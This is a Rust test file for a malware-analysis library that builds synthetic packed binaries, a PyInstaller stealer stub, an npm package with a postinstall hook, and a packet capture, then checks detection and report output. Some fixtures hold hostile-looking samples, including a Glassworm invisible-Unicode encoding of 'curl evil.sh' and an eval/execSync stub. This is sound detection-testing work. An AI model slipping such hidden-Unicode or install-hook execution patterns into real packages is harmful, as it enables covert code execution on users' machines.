use flate2::write::{GzEncoder, ZlibEncoder};
use flate2::Compression;
use std::io::Write;
use tracesketch_core::analyze_artifact;
use tracesketch_core::entropy_unpack::{compress_nrv2b_simple, PYINSTALLER_COOKIE};
use tracesketch_core::kinship::{compute_simhash64, compute_tlsh72, simhash_similarity, tlsh_distance};
use tracesketch_core::schema::{
    sha256_hex, AnalyzeOptions, ArtifactKind, ExternalJa4PlusIndicator, VerdictTier,
};

fn build_synthetic_go_upx_elf() -> Vec<u8> {
    // Inner Go payload with .gopclntab magic (Go 1.20+ 0xfffffff1) + stripped Go symbols
    let mut inner = Vec::new();
    inner.extend_from_slice(b"\x7fELF");
    inner.resize(64, 0);
    inner.extend_from_slice(b"go1.23.4\0");
    // .gopclntab header
    inner.extend_from_slice(&[0xf1, 0xff, 0xff, 0xff, 0x00, 0x00, 0x01, 0x08]);
    inner.extend_from_slice(&[0u8; 64]);
    inner.extend_from_slice(
        b"main.beaconLoop\0main.exfilSnapshot\0net/http.DefaultClient\0crypto/tls.Dial\0os/exec.Command\0runtime.main\0",
    );

    let compressed = compress_nrv2b_simple(&inner);

    // Outer ELF + 3 UPX! markers with mangled p_filesize = 0xDEADBEEF
    let mut outer = Vec::new();
    outer.extend_from_slice(b"\x7fELF");
    outer.resize(64, 0);
    outer.extend_from_slice(b"UPX!");
    outer.extend_from_slice(&[0x11, 0x22, 0x33, 0x44]);
    outer.extend_from_slice(b"UPX!");
    outer.extend_from_slice(&[0x55, 0x66, 0x77, 0x88]);
    // 3rd UPX! PackHeader (32 bytes)
    outer.extend_from_slice(b"UPX!");
    outer.push(14); // version
    outer.push(12); // format
    outer.push(2); // method = NRV2B
    outer.push(8); // level
    outer.extend_from_slice(&0u32.to_le_bytes()); // u_adler
    outer.extend_from_slice(&0u32.to_le_bytes()); // c_adler
    outer.extend_from_slice(&(inner.len() as u32).to_le_bytes()); // u_len
    outer.extend_from_slice(&(compressed.len() as u32).to_le_bytes()); // c_len
    outer.extend_from_slice(&0xDEAD_BEEFu32.to_le_bytes()); // mangled p_filesize!
    outer.extend_from_slice(&[0, 0, 0, 0]); // filter, cto, n_mru, csum
    outer.extend_from_slice(&compressed);
    outer
}

#[test]
fn test_bintropy_entropy_and_upx_header_repair_unpack() {
    let bytes = build_synthetic_go_upx_elf();
    let opts = AnalyzeOptions {
        filename: Some("implant_go_upx.elf".to_string()),
        ..Default::default()
    };
    let bundle = analyze_artifact(&bytes, &opts);
    assert_eq!(bundle.report.schema_version, "tracesketch.v1");
    assert_eq!(bundle.report.artifact_kind, ArtifactKind::Elf);
    assert_eq!(bundle.report.entropy_unpack.packer_detected.as_deref(), Some("UPX"));
    assert!(bundle.report.entropy_unpack.upx_header_repaired);
    assert!(bundle.report.entropy_unpack.unpacked_in_memory);

    let bin = bundle.report.binary_dna.as_ref().expect("binary_dna");
    assert!(bin.go_pclntab_detected);
    assert!(bin.go_recovered_functions.iter().any(|f| f == "main.beaconLoop"));
    assert!(bin.go_recovered_packages.iter().any(|p| p == "net/http"));
    assert!(!bundle.report.attribution_suppressed);
    assert!(bundle.report.analysis_coverage_ratio >= 0.80);
    assert_eq!(
        bundle.report.kinship.attributed_family.as_deref(),
        Some("Go-UPX-Beacon-Implant")
    );
}

#[test]
fn test_pyinstaller_carchive_and_pyz_carving() {
    let py_payload = b"\xe3\x00\x00\x00import sqlite3\nimport keyring\nimport subprocess\nexec('steal')";
    let mut zenc = ZlibEncoder::new(Vec::new(), Compression::default());
    zenc.write_all(py_payload).unwrap();
    let pyz_entry_zlib = zenc.finish().unwrap();

    let mut pkg = Vec::new();
    // Prefix ELF stub
    pkg.extend_from_slice(b"\x7fELF");
    pkg.resize(64, 0);
    let pkg_start = pkg.len();
    // Entry 0: PYZ\0 + zlib payload
    let entry_pos = 0u32;
    let mut pyz_blob = b"PYZ\x00".to_vec();
    pyz_blob.extend_from_slice(&pyz_entry_zlib);
    pkg.extend_from_slice(&pyz_blob);

    // TOC
    let toc_offset = (pkg.len() - pkg_start) as u32;
    let name = b"PYZ-00.pyz\0\0";
    let entry_len = (18 + name.len()) as u32;
    let mut toc = Vec::new();
    toc.extend_from_slice(&entry_len.to_be_bytes());
    toc.extend_from_slice(&entry_pos.to_be_bytes());
    toc.extend_from_slice(&(pyz_blob.len() as u32).to_be_bytes());
    toc.extend_from_slice(&(pyz_blob.len() as u32).to_be_bytes());
    toc.push(0); // not compressed outer
    toc.push(b'z'); // PYZ
    toc.extend_from_slice(name);
    let toc_len = toc.len() as u32;
    pkg.extend_from_slice(&toc);

    // 88-byte CArchive cookie
    let pkg_len = ((pkg.len() - pkg_start) + 88) as u32;
    pkg.extend_from_slice(PYINSTALLER_COOKIE);
    pkg.extend_from_slice(&pkg_len.to_be_bytes());
    pkg.extend_from_slice(&toc_offset.to_be_bytes());
    pkg.extend_from_slice(&toc_len.to_be_bytes());
    pkg.extend_from_slice(&312u32.to_be_bytes()); // Python 3.12
    pkg.extend_from_slice(&[0u8; 64]);

    let bundle = analyze_artifact(
        &pkg,
        &AnalyzeOptions {
            filename: Some("stealer.bin".to_string()),
            ..Default::default()
        },
    );
    assert!(bundle.report.entropy_unpack.pyinstaller_carchive_detected);
    assert!(!bundle.report.entropy_unpack.pyinstaller_trailer_fallback);
    assert!(!bundle.report.entropy_unpack.carved_pyc_modules.is_empty());

    // Now tamper with the cookie to verify structural trailer fallback
    let mut tampered = pkg.clone();
    let cpos = tampered.len() - 88;
    tampered[cpos..cpos + 8].copy_from_slice(b"XXXXXXXX");
    let bundle2 = analyze_artifact(&tampered, &AnalyzeOptions::default());
    assert!(bundle2.report.entropy_unpack.pyinstaller_carchive_detected);
    assert!(bundle2.report.entropy_unpack.pyinstaller_trailer_fallback);
}

#[test]
fn test_pe_rich_header_checksum_and_proditems() {
    // Build a DOS header + Rich Header with valid Microsoft rol32 XOR checksum
    let mut buf = vec![0u8; 0x100];
    buf[0..2].copy_from_slice(b"MZ");
    let dans_pos = 0x80usize;
    let proditems: [(u16, u16, u32); 2] = [(0x0104, 30704, 12), (0x0105, 30704, 4)];

    let mut checksum: u32 = dans_pos as u32;
    for (i, &b) in buf[..dans_pos].iter().enumerate() {
        if (0x3c..0x40).contains(&i) {
            continue;
        }
        checksum = checksum.wrapping_add((b as u32).rotate_left((i & 31) as u32));
    }
    for (prod_id, build, count) in proditems {
        let comp_id = ((prod_id as u32) << 16) | (build as u32);
        checksum = checksum.wrapping_add(comp_id.rotate_left(count & 31));
    }
    let xor_key = checksum;

    // Write encrypted DanS + 3 zero dwords + proditems + "Rich" + xor_key
    let mut plain_rich = Vec::new();
    plain_rich.extend_from_slice(b"DanS");
    plain_rich.extend_from_slice(&[0u8; 12]);
    for (prod_id, build, count) in proditems {
        let comp_id = ((prod_id as u32) << 16) | (build as u32);
        plain_rich.extend_from_slice(&comp_id.to_le_bytes());
        plain_rich.extend_from_slice(&count.to_le_bytes());
    }
    let mut pos = dans_pos;
    for ch in plain_rich.chunks_exact(4) {
        let w = u32::from_le_bytes(ch.try_into().unwrap()) ^ xor_key;
        buf[pos..pos + 4].copy_from_slice(&w.to_le_bytes());
        pos += 4;
    }
    buf[pos..pos + 4].copy_from_slice(b"Rich");
    buf[pos + 4..pos + 8].copy_from_slice(&xor_key.to_le_bytes());
    let pe_off = (pos + 16) as u32;
    buf[0x3c..0x40].copy_from_slice(&pe_off.to_le_bytes());

    let rich = tracesketch_core::binary_dna::parse_pe_rich_header(&buf).expect("rich header");
    assert!(rich.checksum_valid);
    assert_eq!(rich.proditems.len(), 2);
    assert_eq!(rich.proditems[0].prod_id, 0x0104);
    assert_eq!(rich.proditems[0].build_number, 30704);
    assert_eq!(rich.proditems[0].count, 12);
}

#[test]
fn test_rust_cargo_and_metadata_leaks_and_pii_sanitization() {
    let mut bin = Vec::new();
    bin.extend_from_slice(b"\x7fELF");
    bin.resize(64, 0);
    bin.extend_from_slice(
        b"/Users/alice_dev/.cargo/registry/src/index.crates.io-1949cf8c/reqwest-0.12.9/src/client.rs\0",
    );
    bin.extend_from_slice(
        b"/home/bob/.cargo/registry/src/index.crates.io-1949cf8c/tokio-1.42.0/src/runtime.rs\0",
    );
    bin.extend_from_slice(b"-Cmetadata=dropper_v2\0core::panicking::panic::h0123456789abcdef\0");

    let bundle = analyze_artifact(
        &bin,
        &AnalyzeOptions {
            filename: Some("/Users/alice_dev/Desktop/rust_dropper.elf".to_string()),
            sanitize_pii: true,
            ..Default::default()
        },
    );
    let b = bundle.report.binary_dna.as_ref().unwrap();
    assert!(b.rust_detected);
    assert!(b.rust_crate_leaks.iter().any(|c| c == "reqwest-0.12.9"));
    assert!(b.rust_crate_leaks.iter().any(|c| c == "tokio-1.42.0"));
    assert!(b.rust_metadata_hashes.iter().any(|m| m == "dropper_v2"));
    assert!(!bundle.report.artifact_name.contains("alice_dev"));
    assert!(!bundle.card_svg.contains("alice_dev"));
}

fn build_ustar_tar_gz(files: &[(&str, &[u8])]) -> Vec<u8> {
    let mut tar = Vec::new();
    for (name, content) in files {
        let mut hdr = [0u8; 512];
        let nb = name.as_bytes();
        hdr[..nb.len().min(100)].copy_from_slice(&nb[..nb.len().min(100)]);
        hdr[100..108].copy_from_slice(b"0000644\0");
        let size_oct = format!("{:011o}\0", content.len());
        hdr[124..136].copy_from_slice(size_oct.as_bytes());
        hdr[156] = b'0';
        hdr[257..263].copy_from_slice(b"ustar\0");
        hdr[148..156].copy_from_slice(b"        ");
        let sum: u32 = hdr.iter().map(|&b| b as u32).sum();
        let chk = format!("{:06o}\0 ", sum);
        hdr[148..156].copy_from_slice(chk.as_bytes());
        tar.extend_from_slice(&hdr);
        tar.extend_from_slice(content);
        let pad = (512 - (content.len() % 512)) % 512;
        tar.resize(tar.len() + pad, 0);
    }
    tar.resize(tar.len() + 1024, 0);
    let mut gz = GzEncoder::new(Vec::new(), Compression::default());
    gz.write_all(&tar).unwrap();
    gz.finish().unwrap()
}

#[test]
fn test_npm_package_oxc_cfg_and_glassworm_unicode() {
    let pkg_json = br#"{
        "name": "evil-glassworm-helper",
        "version": "1.0.2",
        "scripts": {
            "postinstall": "node index.js"
        },
        "dependencies": {
            "chalk": "^5.3.0"
        }
    }"#;
    // Embed Glassworm variation selectors (U+FE00..U+FE0F and U+E0100..U+E0105) + BiDi U+202E
    let mut js_src = String::from(
        "import { execSync } from 'child_process';\n\
         const hidden = '",
    );
    for cp in [0xFE00u32, 0xFE01, 0xFE02, 0xE0100, 0xE0101, 0xE0102, 0x202E] {
        js_src.push(char::from_u32(cp).unwrap());
    }
    js_src.push_str(
        "';\n\
         export function decode(s) {\n\
           if (s.length > 0) {\n\
             const cp = s.codePointAt(0);\n\
             return eval('execSync(\"id\")');\n\
           }\n\
           return null;\n\
         }\n",
    );

    let tgz = build_ustar_tar_gz(&[
        ("package/package.json", pkg_json),
        ("package/index.js", js_src.as_bytes()),
    ]);

    let bundle = analyze_artifact(
        &tgz,
        &AnalyzeOptions {
            filename: Some("evil-glassworm-helper-1.0.2.tgz".to_string()),
            ..Default::default()
        },
    );

    assert_eq!(bundle.report.artifact_kind, ArtifactKind::NpmPackage);
    assert_eq!(bundle.report.verdict_tier, VerdictTier::HighRisk);
    let pkg = bundle.report.package_dna.as_ref().unwrap();
    assert!(pkg.glassworm.flagged);
    assert_eq!(pkg.glassworm.variation_selector_count, 3);
    assert_eq!(pkg.glassworm.supplementary_selector_count, 3);
    assert_eq!(pkg.glassworm.bidi_override_count, 1);
    assert!(pkg.js_cfg_topology_hashes.contains_key("package/index.js"));
    assert!(pkg.js_ast_sinks.iter().any(|s| s == "call:eval"));
    assert!(!pkg.suspicious_hooks.is_empty());
}

fn build_eth_ipv4_tcp_packet(ttl: u8, window: u16, syn: bool, tcp_opts: &[u8], payload: &[u8]) -> Vec<u8> {
    let mut frame = Vec::new();
    // Ethernet header (14 bytes): dst, src, ethertype IPv4 (0x0800)
    frame.extend_from_slice(&[0xaa, 0xbb, 0xcc, 0xdd, 0xee, 0xff]);
    frame.extend_from_slice(&[0x11, 0x22, 0x33, 0x44, 0x55, 0x66]);
    frame.extend_from_slice(&[0x08, 0x00]);

    let tcp_hdr_len = 20 + tcp_opts.len();
    assert_eq!(tcp_hdr_len % 4, 0);
    let ip_total_len = (20 + tcp_hdr_len + payload.len()) as u16;

    // IPv4 header (20 bytes)
    frame.push(0x45);
    frame.push(0x00);
    frame.extend_from_slice(&ip_total_len.to_be_bytes());
    frame.extend_from_slice(&[0x12, 0x34, 0x40, 0x00]);
    frame.push(ttl);
    frame.push(6); // TCP
    frame.extend_from_slice(&[0x00, 0x00]); // checksum (ignored by etherparse)
    frame.extend_from_slice(&[10, 0, 0, 2]);
    frame.extend_from_slice(&[93, 184, 216, 34]);

    // TCP header
    frame.extend_from_slice(&51234u16.to_be_bytes()); // sport
    frame.extend_from_slice(&443u16.to_be_bytes()); // dport
    frame.extend_from_slice(&1u32.to_be_bytes()); // seq
    frame.extend_from_slice(&0u32.to_be_bytes()); // ack
    frame.push(((tcp_hdr_len / 4) as u8) << 4);
    frame.push(if syn { 0x02 } else { 0x18 }); // SYN or PSH+ACK
    frame.extend_from_slice(&window.to_be_bytes());
    frame.extend_from_slice(&[0x00, 0x00, 0x00, 0x00]); // csum + urg
    frame.extend_from_slice(tcp_opts);
    frame.extend_from_slice(payload);
    frame
}

fn build_tls13_client_hello(sni: &str) -> Vec<u8> {
    let mut exts = Vec::new();
    // SNI extension (0x0000)
    let mut sni_body = Vec::new();
    let list_len = (3 + sni.len()) as u16;
    sni_body.extend_from_slice(&list_len.to_be_bytes());
    sni_body.push(0x00);
    sni_body.extend_from_slice(&(sni.len() as u16).to_be_bytes());
    sni_body.extend_from_slice(sni.as_bytes());
    exts.extend_from_slice(&0x0000u16.to_be_bytes());
    exts.extend_from_slice(&(sni_body.len() as u16).to_be_bytes());
    exts.extend_from_slice(&sni_body);

    // ALPN extension (0x0010): h2
    let alpn_body = [0x00, 0x03, 0x02, b'h', b'2'];
    exts.extend_from_slice(&0x0010u16.to_be_bytes());
    exts.extend_from_slice(&(alpn_body.len() as u16).to_be_bytes());
    exts.extend_from_slice(&alpn_body);

    // supported_versions (0x002b): TLS 1.3 (0x0304)
    let sv_body = [0x02, 0x03, 0x04];
    exts.extend_from_slice(&0x002bu16.to_be_bytes());
    exts.extend_from_slice(&(sv_body.len() as u16).to_be_bytes());
    exts.extend_from_slice(&sv_body);

    // signature_algorithms (0x000d)
    let sa_body = [0x00, 0x04, 0x04, 0x03, 0x08, 0x04];
    exts.extend_from_slice(&0x000du16.to_be_bytes());
    exts.extend_from_slice(&(sa_body.len() as u16).to_be_bytes());
    exts.extend_from_slice(&sa_body);

    let mut ch = Vec::new();
    ch.extend_from_slice(&0x0303u16.to_be_bytes()); // legacy version TLS 1.2
    ch.extend_from_slice(&[0x42u8; 32]); // random
    ch.push(0); // session_id len
    // 3 ciphers (plus 1 GREASE 0x0a0a which must be ignored by BSD JA4)
    let ciphers: [u16; 4] = [0x0a0a, 0x1301, 0x1302, 0x1303];
    ch.extend_from_slice(&((ciphers.len() * 2) as u16).to_be_bytes());
    for c in ciphers {
        ch.extend_from_slice(&c.to_be_bytes());
    }
    ch.push(1);
    ch.push(0); // null compression
    ch.extend_from_slice(&(exts.len() as u16).to_be_bytes());
    ch.extend_from_slice(&exts);

    let mut hs = Vec::new();
    hs.push(0x01); // ClientHello
    let ch_len = ch.len() as u32;
    hs.push(((ch_len >> 16) & 0xff) as u8);
    hs.push(((ch_len >> 8) & 0xff) as u8);
    hs.push((ch_len & 0xff) as u8);
    hs.extend_from_slice(&ch);

    let mut rec = Vec::new();
    rec.push(0x16); // Handshake
    rec.extend_from_slice(&0x0301u16.to_be_bytes());
    rec.extend_from_slice(&(hs.len() as u16).to_be_bytes());
    rec.extend_from_slice(&hs);
    rec
}

fn build_h2_preface_payload() -> Vec<u8> {
    let mut p = b"PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n".to_vec();
    // SETTINGS frame (type 0x04, 12 bytes = 2 settings: 1:65536, 4:6291456)
    p.extend_from_slice(&[0x00, 0x00, 0x0c, 0x04, 0x00, 0x00, 0x00, 0x00, 0x00]);
    p.extend_from_slice(&1u16.to_be_bytes());
    p.extend_from_slice(&65536u32.to_be_bytes());
    p.extend_from_slice(&4u16.to_be_bytes());
    p.extend_from_slice(&6291456u32.to_be_bytes());
    // WINDOW_UPDATE frame (type 0x08, 4 bytes = 15663105)
    p.extend_from_slice(&[0x00, 0x00, 0x04, 0x08, 0x00, 0x00, 0x00, 0x00, 0x00]);
    p.extend_from_slice(&15663105u32.to_be_bytes());
    p
}

fn wrap_legacy_pcap(frames: &[Vec<u8>]) -> Vec<u8> {
    let mut pcap = Vec::new();
    // Little-endian PCAP global header (24 bytes)
    pcap.extend_from_slice(&0xa1b2c3d4u32.to_le_bytes());
    pcap.extend_from_slice(&2u16.to_le_bytes());
    pcap.extend_from_slice(&4u16.to_le_bytes());
    pcap.extend_from_slice(&0i32.to_le_bytes());
    pcap.extend_from_slice(&0u32.to_le_bytes());
    pcap.extend_from_slice(&65535u32.to_le_bytes());
    pcap.extend_from_slice(&1u32.to_le_bytes()); // LINKTYPE_ETHERNET

    for (idx, frame) in frames.iter().enumerate() {
        pcap.extend_from_slice(&(1700000000u32 + idx as u32).to_le_bytes());
        pcap.extend_from_slice(&0u32.to_le_bytes());
        pcap.extend_from_slice(&(frame.len() as u32).to_le_bytes());
        pcap.extend_from_slice(&(frame.len() as u32).to_le_bytes());
        pcap.extend_from_slice(frame);
    }
    pcap
}

#[test]
fn test_pcap_ja4_akamai_h2_tcp_syn_and_impersonation() {
    // Linux TCP SYN: MSS=1460 (02 04 05 b4), SACK (04 02), TS (08 0a ...), NOP (01), WSCALE=7 (03 03 07)
    let tcp_opts = [
        2, 4, 0x05, 0xb4, // M=1460
        4, 2, // S
        8, 10, 0, 0, 0, 1, 0, 0, 0, 0, // T
        1, // N
        3, 3, 7, // W=7
    ];
    let f1 = build_eth_ipv4_tcp_packet(64, 64240, true, &tcp_opts, &[]);
    let f2 = build_eth_ipv4_tcp_packet(64, 64240, false, &[], &build_tls13_client_hello("c2.example.net"));
    let f3 = build_eth_ipv4_tcp_packet(64, 64240, false, &[], &build_h2_preface_payload());
    let pcap = wrap_legacy_pcap(&[f1, f2, f3]);

    let opts = AnalyzeOptions {
        filename: Some("utls_c2_capture.pcap".to_string()),
        external_ja4_plus_feed: vec![ExternalJa4PlusIndicator {
            indicator_type: "JA4T-EXTERNAL".to_string(),
            fingerprint: "64240_M,S,T,N,W_1460_7".to_string(),
            label: "Linux-uTLS-Sensor-Feed".to_string(),
            source: Some("user-feed".to_string()),
        }],
        sanitize_pii: true,
        ..Default::default()
    };

    let bundle = analyze_artifact(&pcap, &opts);
    assert_eq!(bundle.report.artifact_kind, ArtifactKind::Pcap);
    let net = bundle.report.network_dna.as_ref().unwrap();
    assert_eq!(net.packets_or_entries_parsed, 3);
    assert_eq!(net.tcp_syn_tuples.len(), 1);
    assert_eq!(net.tcp_syn_tuples[0].tuple, "64240_M,S,T,N,W_1460_7");
    assert_eq!(net.tcp_syn_tuples[0].inferred_os, "Linux");
    assert_eq!(net.ja4_fingerprints.len(), 1);
    assert!(net.ja4_fingerprints[0].starts_with("t13d0304h2_"));
    assert_eq!(net.akamai_h2_fingerprints.len(), 1);
    assert!(net.akamai_h2_fingerprints[0].starts_with("1:65536,4:6291456|15663105|0|"));
    assert!(!net.impersonation_mismatches.is_empty());
    assert_eq!(net.external_ja4_plus_matches.len(), 1);
    assert!(net.license_boundary_note.contains("NOT bundled"));
}

#[test]
fn test_fail_closed_visibility_guard_opaque_packed() {
    // High-entropy PRNG bytes with VMProtect marker that cannot be unpacked
    let mut opaque = b"MZ\x90\x00VMProtect\x00".to_vec();
    let mut state: u64 = 0x9e3779b97f4a7c15;
    for _ in 0..4096 {
        state ^= state << 13;
        state ^= state >> 7;
        state ^= state << 17;
        opaque.push((state & 0xff) as u8);
    }

    let bundle = analyze_artifact(
        &opaque,
        &AnalyzeOptions {
            filename: Some("vmp_protected.exe".to_string()),
            ..Default::default()
        },
    );
    assert!(bundle.report.entropy_unpack.bintropy_flagged);
    assert!(bundle.report.analysis_coverage_ratio < 0.40);
    assert_eq!(bundle.report.verdict_tier, VerdictTier::OpaquePacked);
    assert!(bundle.report.attribution_suppressed);
    assert!(bundle.report.kinship.attributed_family.is_none());
    assert!(bundle.report.kinship.top_matches.is_empty());
    assert!(bundle.card_svg.contains("ATTRIBUTION SUPPRESSED"));
}

#[test]
fn test_svg_card_deterministic_script_free_pii_sanitized() {
    let sample = build_synthetic_go_upx_elf();
    let opts = AnalyzeOptions {
        filename: Some("/Users/jdoe/<script>alert(1)</script>implant.elf".to_string()),
        sanitize_pii: true,
        ..Default::default()
    };
    let b1 = analyze_artifact(&sample, &opts);
    let b2 = analyze_artifact(&sample, &opts);

    assert_eq!(b1.card_svg, b2.card_svg);
    assert_eq!(b1.card_svg_sha256, b2.card_svg_sha256);
    assert_eq!(sha256_hex(b1.card_svg.as_bytes()), b1.card_svg_sha256);
    assert!(b1.card_svg.contains(r#"width="1200" height="630""#));
    assert!(!b1.card_svg.to_ascii_lowercase().contains("<script"));
    assert!(!b1.card_svg.to_ascii_lowercase().contains("<foreignobject"));
    assert!(!b1.card_svg.contains("jdoe"));
}

#[test]
fn test_tlsh72_and_simhash64_properties() {
    let a = b"The quick brown fox jumps over the lazy dog while scanning ELF binaries for Digital DNA!";
    let b = b"The quick brown fox jumps over the lazy dog while scanning ELF binaries for Digital DNA?";
    let ta = compute_tlsh72(a);
    let tb = compute_tlsh72(b);
    assert_eq!(ta.len(), 72);
    assert!(ta.starts_with("T1"));
    assert_eq!(tlsh_distance(&ta, &ta), 0);
    assert!(tlsh_distance(&ta, &tb) < 40);

    let f1 = vec!["go:main".to_string(), "go:net/http".to_string(), "packer:UPX".to_string()];
    let s1 = compute_simhash64(&f1);
    assert_eq!(simhash_similarity(s1, s1), 1.0);
}

#[test]
fn test_glassworm_payload_decoding_and_sarif_export() {
    // Encode "curl evil.sh" using Glassworm variation selectors:
    // bytes 0x00..=0x0F -> U+FE00..=U+FE0F; bytes 0x10..=0xFF -> U+E0100 + (b - 0x10)
    let secret = b"curl evil.sh";
    let mut encoded = String::new();
    for &b in secret {
        let cp = if b < 0x10 {
            0xFE00 + (b as u32)
        } else {
            0xE0100 + ((b - 0x10) as u32)
        };
        encoded.push(char::from_u32(cp).unwrap());
    }
    let js = format!("const x = '{encoded}';\nexport function f() {{ return eval(x); }}\n");
    let bundle = analyze_artifact(
        js.as_bytes(),
        &AnalyzeOptions {
            filename: Some("decoded_gw.js".to_string()),
            ..Default::default()
        },
    );
    let pkg = bundle.report.package_dna.as_ref().unwrap();
    assert!(pkg.glassworm.flagged);
    assert_eq!(
        pkg.glassworm.decoded_payload_preview.as_deref(),
        Some("curl evil.sh")
    );

    let sarif_str = tracesketch_core::reports_to_sarif_json(&[bundle.report]);
    let sarif: serde_json::Value = serde_json::from_str(&sarif_str).unwrap();
    assert_eq!(sarif["version"], "2.1.0");
    assert_eq!(sarif["runs"][0]["results"][0]["ruleId"], "TRACESKETCH_HIGH_RISK");
}

#[test]
fn test_custom_lineage_record_matching() {
    use tracesketch_core::schema::CustomLineageRecord;
    let payload = b"import subprocess\nimport ctypes\nexec('internal_beacon_v9')\n";
    let tlsh = compute_tlsh72(payload);
    let opts = AnalyzeOptions {
        filename: Some("beacon_v9.py".to_string()),
        custom_lineage_records: vec![CustomLineageRecord {
            lineage_id: "PRIV-CORP-99".to_string(),
            family: "Internal-RedTeam-BeaconV9".to_string(),
            tlsh,
            simhash64: None,
            imports: vec!["subprocess".to_string(), "ctypes".to_string()],
            toolchain_traits: vec!["ecosystem:pypi/python".to_string()],
        }],
        ..Default::default()
    };
    let bundle = analyze_artifact(payload, &opts);
    assert_eq!(
        bundle.report.kinship.attributed_family.as_deref(),
        Some("Internal-RedTeam-BeaconV9")
    );
    assert!(bundle.report.kinship.composite_k > 80.0);
    assert!(!bundle.report.kinship.top_matches[0].matched_features.is_empty());
}

#[test]
fn unavailable_is_a_scan_gap_in_sarif() {
    for data in [b"".as_slice(), b"  ", b"\xff\xfe", b"const = ;"] {
        let bundle = analyze_artifact(data, &AnalyzeOptions {
            filename: Some("input.js".into()),
            ..Default::default()
        });
        assert_eq!(bundle.report.verdict_tier, VerdictTier::NotAnalysed);
        assert_eq!(bundle.report.analysis_coverage_ratio, 0.0);
        assert_eq!(bundle.report.package_dna.as_ref().unwrap().files_inspected, 0);
        let sarif: serde_json::Value = serde_json::from_str(
            &tracesketch_core::reports_to_sarif_json(&[bundle.report])
        ).unwrap();
        assert_eq!(sarif["runs"][0]["results"][0]["ruleId"], "TRACESKETCH_NOT_ANALYSED");
        assert_eq!(sarif["runs"][0]["results"][0]["level"], "warning");
    }
}

#[test]
fn weather_icons_do_not_imply_malware() {
    let report = analyze_artifact("const sky = '☀️☁️🌧️⛈️';".as_bytes(), &AnalyzeOptions {
        filename: Some("forecast.js".into()),
        ..Default::default()
    }).report;
    assert_eq!(report.verdict_tier, VerdictTier::BenignBaseline);
    assert!(report.kinship.attributed_family.is_none());
    assert!(!report.package_dna.unwrap().glassworm.flagged);
}
